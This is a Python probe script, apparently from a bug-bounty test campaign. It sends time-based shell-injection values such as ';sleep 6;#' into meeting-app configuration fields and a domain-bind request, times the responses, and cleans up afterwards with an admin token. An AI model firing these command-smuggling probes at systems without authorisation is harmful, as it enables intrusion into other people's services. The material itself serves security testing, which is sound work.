#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""phase16c: time-based shell-injection probes on meeting-app config/generate and domain bind; cleanup after."""
import json, os, sys, time
HERE = os.path.dirname(os.path.abspath(__file__)); ROOT = os.path.dirname(HERE)
sys.path.insert(0, os.path.join(ROOT, "phase4"))
from bbr_client import send, jbody
P = "http://127.0.0.1:7897"
T = open(os.path.join(ROOT, "phase15", "admin_token.txt"), encoding="utf-8").read().strip()
out = []
def call(tag, method, path, body=None, token=T, timeout=45, gap=0.8, form=None):
    r = send(method, path, token=token, json_body=body, form=form, proxy=P, timeout=timeout)
    j = jbody(r, 800)
    rec = {"tag": tag, "method": method, "path": path, "status": r.get("status"), "ms": r.get("ms"), "body": j}
    out.append(rec)
    print(tag, r.get("status"), r.get("ms"), json.dumps(j, ensure_ascii=False)[:360], flush=True)
    if gap: time.sleep(gap)
    return j

# 1) meeting
j = call("meeting_create", "POST", "/api/meeting/create", {"password": "4826"})
mid = None
if (j or {}).get("code") == 0:
    d = j.get("data") or {}
    mid = d.get("meetingId") or d.get("roomId") or d.get("id")
print("meetingId:", mid, flush=True)
if mid:
    call("app_cfg_benign", "POST", "/api/meeting-app/config", {"meetingId": mid, "appName": "q7k2benign", "version": "1.0", "origin": "https://yjkftzczczc.yjkft.bbroot.com"})
    call("app_gen_benign", "POST", "/api/meeting-app/generate", {"meetingId": mid}, timeout=45)
    call("app_status_benign", "GET", "/api/meeting-app/status/" + mid)
    # injection metacharacters in fields
    call("app_cfg_inj", "POST", "/api/meeting-app/config", {"meetingId": mid, "appName": "q7k2;sleep 6;#", "version": "1.0;sleep 6;#", "origin": "https://yjkftzczczc.yjkft.bbroot.com;sleep 6;#"})
    call("app_gen_inj", "POST", "/api/meeting-app/generate", {"meetingId": mid}, timeout=45)
    call("app_status_inj", "GET", "/api/meeting-app/status/" + mid)
    call("meeting_end", "POST", "/api/meeting/end", {"meetingId": mid})

# 2) domain bind shell injection probe (cleanup via admin delete)
call("domain_bind_inj", "POST", "/api/domain/bind", {"domain": "q7k2test;sleep 6;#.example.com"}, timeout=45)
j = call("domain_list_after", "GET", "/api/domain/list")
for d in ((j or {}).get("data") or []):
    if isinstance(d, dict) and "q7k2" in str(d.get("domain", "")):
        call("admin_domain_delete", "DELETE", "/api/admin/domains/%s" % d.get("id"))
call("domain_list_final", "GET", "/api/domain/list")

json.dump(out, open(os.path.join(HERE, "evidence", "p16_meeting_domain_inj.json"), "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("saved")
